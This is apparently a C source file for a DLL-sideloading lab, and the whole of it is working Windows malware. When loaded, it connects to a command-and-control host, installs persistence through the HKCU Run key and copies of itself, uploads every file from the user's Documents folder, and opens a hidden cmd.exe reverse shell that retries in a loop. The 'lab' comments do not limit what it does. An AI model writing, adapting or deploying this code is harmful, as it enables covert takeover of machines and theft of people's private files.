// acmehelper.c - lab DLL for DLL sideloading demo (isolated lab use only).
// Flow: background loop -> connect to lab C2 -> persistence ->
// collect Documents files -> interactive cmd.exe session -> retry.
// FLAG (lab tracking marker): FLAG{safe_dll_sideloading_lab}

#include <winsock2.h>   
#include <ws2tcpip.h>
#include <windows.h>
#include <shlobj.h>
#include <strsafe.h>
#include <stdio.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shlwapi.lib")

#define LAB_HOST_DEFAULT     "192.168.6.132"  // default lab C2; override via LAB_HOST
#define LAB_PORT_DEFAULT     "4444"           // override via LAB_PORT
#define CONNECT_TIMEOUT_SEC  10
#define IO_TIMEOUT_SEC       120
#define RETRY_DELAY_SEC      15
#define SHELL_WAIT_TIMEOUT_SEC 30             // cap on waiting for pump threads
#define BUF_SIZE             4096
#define MAX_SEND_SIZE        (10 * 1024 * 1024) // per-file transfer cap

EXTERN_C IMAGE_DOS_HEADER __ImageBase;        // resolves this DLL's own path

static SOCKET g_sock = INVALID_SOCKET;

// Connect with a real timeout: non-blocking connect -> select -> SO_ERROR.
static SOCKET ConnectToC2(void)
{
    WSADATA wsa;
    SOCKET sock = INVALID_SOCKET;
    struct addrinfo hints, *res = NULL;
    u_long mode = 1;
    int rc, so_err = 0, len = sizeof(so_err);
    struct timeval tv = { CONNECT_TIMEOUT_SEC, 0 };
    fd_set wset;
    DWORD io_ms = IO_TIMEOUT_SEC * 1000;
    char port[8];
    BOOL wsaStarted = FALSE;

    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
        return INVALID_SOCKET;
    wsaStarted = TRUE;

    char host[128] = LAB_HOST_DEFAULT;
    char *env = getenv("LAB_HOST");
    if (env && *env) {
        strncpy(host, env, sizeof(host) - 1);
        host[sizeof(host) - 1] = 0;
    }
    strncpy(port, LAB_PORT_DEFAULT, sizeof(port) - 1);
    port[sizeof(port) - 1] = 0;
    env = getenv("LAB_PORT");
    if (env && *env) {
        strncpy(port, env, sizeof(port) - 1);
        port[sizeof(port) - 1] = 0;
    }

    ZeroMemory(&hints, sizeof hints);
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, port, &hints, &res) != 0 || !res)
        goto fail;

    sock = socket(res->ai_family, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET)
        goto fail;

    ioctlsocket(sock, FIONBIO, &mode);
    rc = connect(sock, res->ai_addr, (int)res->ai_addrlen);
    if (rc == SOCKET_ERROR && WSAGetLastError() != WSAEWOULDBLOCK)
        goto fail;

    FD_ZERO(&wset);
    FD_SET(sock, &wset);
    if (select(0, NULL, &wset, NULL, &tv) <= 0)
        goto fail;
    if (getsockopt(sock, SOL_SOCKET, SO_ERROR, (char *)&so_err, &len) || so_err)
        goto fail;

    mode = 0;   // back to blocking with I/O timeouts
    ioctlsocket(sock, FIONBIO, &mode);
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (char *)&io_ms, sizeof io_ms);
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char *)&io_ms, sizeof io_ms);

    freeaddrinfo(res);
    return sock;   // WSACleanup deferred to session teardown

fail:
    if (res) freeaddrinfo(res);
    if (sock != INVALID_SOCKET) closesocket(sock);
    if (wsaStarted) WSACleanup();
    return INVALID_SOCKET;
}

typedef struct {
    HANDLE hPipe;
    HANDLE hProcess;
} PIPECTX;

// cmd stdout -> socket
static DWORD WINAPI PipeToSocket(LPVOID arg)
{
    PIPECTX *ctx = (PIPECTX *)arg;
    char buf[BUF_SIZE];
    DWORD n;
    for (;;) {
        if (!ReadFile(ctx->hPipe, buf, sizeof buf, &n, NULL) || n == 0)
            break;
        if (send(g_sock, buf, n, 0) <= 0)
            break;
    }
    return 0;
}

// socket -> cmd stdin; kills cmd on disconnect so the outer loop survives
static DWORD WINAPI SocketToPipe(LPVOID arg)
{
    PIPECTX *ctx = (PIPECTX *)arg;
    char buf[BUF_SIZE];
    DWORD n;
    int r;
    for (;;) {
        r = recv(g_sock, buf, sizeof buf, 0);
        if (r <= 0)
            break;
        if (!WriteFile(ctx->hPipe, buf, (DWORD)r, &n, NULL) || n != (DWORD)r)
            break;
    }
    if (ctx->hProcess)
        TerminateProcess(ctx->hProcess, 0);
    return 0;
}

// Reverse shell: hidden cmd.exe wired to the socket via two anonymous pipes.
// Waits for BOTH pump threads before cleanup to avoid socket races.
static void RunShell(SOCKET sock)
{
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE outR = NULL, outW = NULL, inR = NULL, inW = NULL;
    PIPECTX ctxOut, ctxIn;
    HANDLE hIn = NULL, hOut = NULL;
    char cmd[] = "cmd.exe";
    char banner[] = "[acmehelper] lab shell session\r\n";

    g_sock = sock;
    send(sock, banner, (int)sizeof(banner) - 1, 0);

    if (!CreatePipe(&outR, &outW, &sa, 0))
        goto done;
    if (!CreatePipe(&inR, &inW, &sa, 0)) {
        CloseHandle(outR);
        CloseHandle(outW);
        goto done;
    }

    ZeroMemory(&si, sizeof si);
    si.cb = sizeof si;
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput = inR;
    si.hStdOutput = outW;
    si.hStdError = outW;

    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(outR);
        CloseHandle(outW);
        CloseHandle(inR);
        CloseHandle(inW);
        goto done;
    }
    CloseHandle(pi.hThread);
    CloseHandle(outW);   // parent keeps only the ends it uses
    CloseHandle(inR);

    ctxOut.hPipe = outR;
    ctxOut.hProcess = pi.hProcess;
    ctxIn.hPipe = inW;
    ctxIn.hProcess = pi.hProcess;

    hIn  = CreateThread(NULL, 0, SocketToPipe, &ctxIn,  0, NULL);
    hOut = CreateThread(NULL, 0, PipeToSocket, &ctxOut, 0, NULL);

    if (hIn) {
        WaitForSingleObject(hIn, SHELL_WAIT_TIMEOUT_SEC * 1000);
        CloseHandle(hIn);
    }
    if (hOut) {
        WaitForSingleObject(hOut, SHELL_WAIT_TIMEOUT_SEC * 1000);
        CloseHandle(hOut);
    }

    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hProcess);
    CloseHandle(outR);
    CloseHandle(inW);

done:
    g_sock = INVALID_SOCKET;
    closesocket(sock);
    WSACleanup();   // balances this cycle's WSAStartup
}

static BOOL BuildLabDir(char *destDir, size_t destDirSize)
{
    char base[MAX_PATH];
    if (FAILED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, base)))
        return FALSE;
    if (FAILED(StringCchPrintfA(destDir, destDirSize, "%s\\AcmeHelper", base)))
        return FALSE;
    CreateDirectoryA(destDir, NULL);
    return TRUE;
}

// Persistence: copy EXE+DLL to %APPDATA%\AcmeHelper + HKCU Run key.
// CopyFileA overwrites -> idempotent, self-repairing on each cycle.
static void InstallPersistence(void)
{
    char exePath[MAX_PATH], dllPath[MAX_PATH], destDir[MAX_PATH];
    char d1[MAX_PATH * 2], d2[MAX_PATH * 2], cmdLine[MAX_PATH * 2];
    HKEY hk;

    if (GetModuleFileNameA(NULL, exePath, MAX_PATH) == 0)            // host EXE
        return;
    if (GetModuleFileNameA((HMODULE)&__ImageBase, dllPath, MAX_PATH) == 0) // this DLL
        return;
    if (!BuildLabDir(destDir, sizeof destDir))
        return;

    if (FAILED(StringCchPrintfA(d1, sizeof d1, "%s\\AcmeViewer.exe", destDir)))
        return;
    if (FAILED(StringCchPrintfA(d2, sizeof d2, "%s\\acmehelper.dll", destDir)))
        return;

    CopyFileA(exePath, d1, FALSE);
    CopyFileA(dllPath, d2, FALSE);

    if (FAILED(StringCchPrintfA(cmdLine, sizeof cmdLine, "\"%s\"", d1)))
        return;

    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, NULL, 0, KEY_SET_VALUE, NULL, &hk, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(hk, "AcmeHelper", 0, REG_SZ,
                       (BYTE *)cmdLine, (DWORD)strlen(cmdLine) + 1);
        RegCloseKey(hk);
    }
}

// Exfil frame: "TAG|name|size|nameLen\r\n"
static void SendFrame(SOCKET sock, const char *tag,
                      const char *fileName, long long size)
{
    char header[512];
    int hl = StringCchPrintfA(header, sizeof header, "%s|%s|%lld|%lu\r\n",
                              tag, fileName, size,
                              (unsigned long)strlen(fileName)) == S_OK
             ? (int)strlen(header) : 0;
    if (hl > 0)
        send(sock, header, hl, 0);
}

// Streams one file: FILESTART ... raw bytes ... FILEEND.
// Returns FALSE on network failure so the caller stops enumerating.
static BOOL SendFileContent(SOCKET sock, const char *fullPath,
                            const char *fileName)
{
    HANDLE hFile;
    LARGE_INTEGER fsize;
    char buf[BUF_SIZE];
    char skip[256];
    int n;
    DWORD nRead;

    hFile = CreateFileA(fullPath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        return TRUE;   // unreadable: skip, keep going

    if (!GetFileSizeEx(hFile, &fsize)) {
        CloseHandle(hFile);
        return TRUE;
    }
    if (fsize.QuadPart > MAX_SEND_SIZE) {
        n = StringCchPrintfA(skip, sizeof skip, "SKIP|%s|%lld\r\n",
                             fileName, fsize.QuadPart) == S_OK
            ? (int)strlen(skip) : 0;
        if (n) send(sock, skip, n, 0);
        CloseHandle(hFile);
        return TRUE;
    }

    SendFrame(sock, "FILESTART", fileName, fsize.QuadPart);
    while (ReadFile(hFile, buf, sizeof buf, &nRead, NULL) && nRead > 0) {
        if (send(sock, buf, nRead, 0) == SOCKET_ERROR) {
            CloseHandle(hFile);
            return FALSE;   // network dead
        }
    }
    SendFrame(sock, "FILEEND", fileName, fsize.QuadPart);
    CloseHandle(hFile);
    return TRUE;
}

static void CollectDocuments(SOCKET sock)
{
    char docs[MAX_PATH], pattern[MAX_PATH * 2], fullPath[MAX_PATH * 2];
    WIN32_FIND_DATAA fd;
    HANDLE hFind;

    if (FAILED(SHGetFolderPathA(NULL, CSIDL_MYDOCUMENTS, NULL, 0, docs)))
        return;
    if (FAILED(StringCchPrintfA(pattern, sizeof pattern, "%s\\*.*", docs)))
        return;

    hFind = FindFirstFileA(pattern, &fd);
    if (hFind == INVALID_HANDLE_VALUE)
        return;

    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
            continue;
        if (FAILED(StringCchPrintfA(fullPath, sizeof fullPath,
                                    "%s\\%s", docs, fd.cFileName)))
            continue;
        if (!SendFileContent(sock, fullPath, fd.cFileName))
            break;   // stop on first network failure
    } while (FindNextFileA(hFind, &fd));
    FindClose(hFind);
}

static DWORD WINAPI ReconnectLoop(LPVOID arg)
{
    (void)arg;
    for (;;) {
        SOCKET sock = ConnectToC2();
        if (sock != INVALID_SOCKET) {
            InstallPersistence();
            CollectDocuments(sock);
            RunShell(sock);   // blocks until the session ends
        }
        Sleep(RETRY_DELAY_SEC * 1000);
    }
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved)
{
    (void)lpReserved;
    if (reason == DLL_PROCESS_ATTACH)
        DisableThreadLibraryCalls(hModule);
    return TRUE;
}

__declspec(dllexport) void LabFunction(void)
{
    // detached thread: returns immediately, loop keeps running
    HANDLE h = CreateThread(NULL, 0, ReconnectLoop, NULL, 0, NULL);
    if (h)
        CloseHandle(h);
}
